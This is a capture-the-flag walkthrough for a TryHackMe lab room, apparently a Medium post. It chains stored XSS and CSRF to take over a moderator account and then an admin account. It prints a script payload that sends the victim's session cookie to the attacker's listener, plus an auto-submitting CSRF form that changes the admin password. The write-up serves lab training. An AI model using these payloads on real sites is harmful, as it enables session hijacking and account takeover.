# TryHackMe What’s Your Name

- **Source URL:** https://medium.com/@ziy4d0x/tryhackme-whatisyourname-from-xss-to-full-account-takeover-3d50a2692f2b?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@ziy4d0x
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15009 (id 15009)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
*Chaining Stored XSS and CSRF to Compromise Moderator and Admin Accounts*

### Introduction

*In this write-up, I will walk through my approach to solving the* [*WhatIsYourName CTF*](https://tryhackme.com/room/whatsyourname) *on* [*TryHackMe*](https://tryhackme.com/)*.*

*I’ll cover the reconnaissance process, JavaScript inspection, Stored XSS exploitation, cookie security, and CSRF attacks to understand how these vulnerabilities can be chained together to compromise privileged accounts.*

🎯 The goal is to gain access to the moderator account, exploit the password-change functionality, and retrieve the admin flag.

### Stage 1: Reconnaissance

Let’s start with an Nmap scan:

nmap 10.130.185.32 -sV -p-

*Results*

The scan revealed the available services running on the target. Since HTTP was available, I moved on to web enumeration.

According to the room instructions, we need to add the target hostname to our /etc/hosts file.

sudo nano /etc/hosts

Add the following entry:

After saving the changes, I opened the website in Firefox.

### Stage 2: Web Enumeration

Since HTTP is available, I navigated to:

http://worldwap.thm

The website redirected me to:

http://worldwap.thm/public/html/

After exploring the application, I found the registration functionality.

One interesting detail was the message indicating that the site moderator would review registration details.

This gave me an idea: what if I could inject something into my registration details that would execute when the moderator reviewed them?

### Stage 3: Stored XSS Discovery & Moderator Cookie Theft

Before testing the registration form, I inspected the cookies the application set using the browser’s developer tools.

I noticed two important details:

- The session cookie was missing the HttpOnly attribute.
- The cookie used domain=.worldwap.thm.

The missing HttpOnly attribute meant JavaScript could potentially access the cookie through document.cookie.

Also, the domain attribute allowed the cookie to be shared across the application’s subdomains, using\*.worldwap.thm.

Remembering that the moderator reviews registration details, I focused on the Name field.

#### Setting Up a Listener

I started a Python HTTP server:

I then tested an external JavaScript reference in the fields:

After the moderator reviewed the registration, I received requests on my listener.

This confirmed that the moderator’s browser could reach my machine and request an external JavaScript file.

#### Stealing the Moderator Cookie

Since the cookie was accessible through JavaScript, I used the following payload to send its Base64-encoded value to my listener:

`<script>fetch('http://Machine-IP/?'+btoa(document.cookie));</script>`
After the moderator reviewed the submitted registration, I received a request containing the encoded cookie.

I decoded the received value using cyberchef Tool:

The decoded result contained the moderator’s PHP session cookie.

#### Accessing the Moderator Account

With the moderator’s session cookie, I replaced my current session cookie in the browser.

I then revisited :

http://worldwap.thm/public/html/

The application recognized the session and redirected me to the dashboard.

Remembering that the cookie was configured for .worldwap.thm, I visited the login subdomain:

http://login.worldwap.thm/login.php

Instead of showing the login page, the application redirected me to:

http://login.worldwap.thm/profile.php

There, I successfully accessed the moderator profile and retrieved the first flag.

### Stage 4: Admin Account Takeover Through CSRF

After gaining access to the moderator account, I started exploring the login application.

Two endpoints caught my attention:

http://login.worldwap.thm/change\_password.php

http://login.worldwap.thm/chat.php

The first endpoint handled password changes, while the second allowed communication with the admin user.

I decided to investigate the password-change functionality first.

#### Inspecting the Password Change Request

I opened Burp Suite and intercepted a legitimate password-change request.

The request looked like this:

The interesting part was that the request required only one parameter:

new\_password=newpassword

I couldn’t see any CSRF token in the request.

This suggested that the password-change functionality might be vulnerable to CSRF.

#### Creating the CSRF Page

To test this, I created an HTML page containing a form that automatically submits a POST request to the password-change endpoint.

I saved it as csrf.html:

\<!DOCTYPE html>

\<html>

\<head>

\<title>CSRF\</title>

\</head>

\<body>

\<form id="csrf"

action="http://login.worldwap.thm/change\_password.php"

enctype="application/x-www-form-urlencoded"

method="POST">

\<input name="new\_password"

type="hidden"

value="NewPassword123">

\</form>

\<script>

document.getElementById("csrf").submit();

\</script>

\</body>

\</html>

The form contains a hidden password field, and JavaScript automatically submits it when the page loads.

#### Hosting the CSRF Page

I created a directory on Kali to store the HTML file:

mkdir -p \~/csrf

cd \~/csrf

nano csrf.html

Then, I started a Python HTTP server:

python3 -m http.server 80

My page was accessible through:

http://192.168.136.194:8888/csrf.html

#### Triggering the CSRF Attack

The application also provided a chat functionality that allowed messages to be sent to the admin user.

I used this functionality to deliver the link to my hosted page.

When the admin visited the page, the browser automatically submitted the password-change form.

If the browser included the authenticated session cookie and the application accepted the request, the admin password would be changed.

#### Logging in as Admin

After the password-change request was successfully processed, I returned to the login page and used the new password.

I was successfully authenticated as the admin user and redirected to:

The admin profile displayed the second flag.

*At the end, I hope you enjoyed reading this write-up and found it useful and informative.*
